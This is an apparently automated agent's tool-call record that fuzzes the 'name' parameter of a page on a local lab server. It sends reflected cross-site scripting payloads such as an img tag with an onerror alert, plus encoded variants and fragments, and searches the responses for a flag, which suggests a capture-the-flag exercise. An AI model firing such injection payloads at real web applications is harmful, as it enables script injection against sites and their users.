# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"concurrent":1,"fuzztag":true,"include-code":"200","max-body-size":1400,"max-requests":30,"query":{"name":"{{params(p)}}"},"regexp-match":"solution-text.{0,150}|flag\\{.{0,100}","timeout":10,"url":"http://127.0.0.1:33082/page","variables":{"p":["\"\u003e\u003cimg src=x onerror=alert('XSS')\u003e\"\u003e","%22%3E%3Cimg%20src=x%20onerror=alert('XSS')%3E","onerror","alert","alert('XSS')","onerror=alert","XSS","xss","\u003cimg\u003e","\u003cimg src\u003e","\"\u003cimg","\u003e","\u003c","\"\u003e"]}},"identifier":"probe_solution_regex"}
```

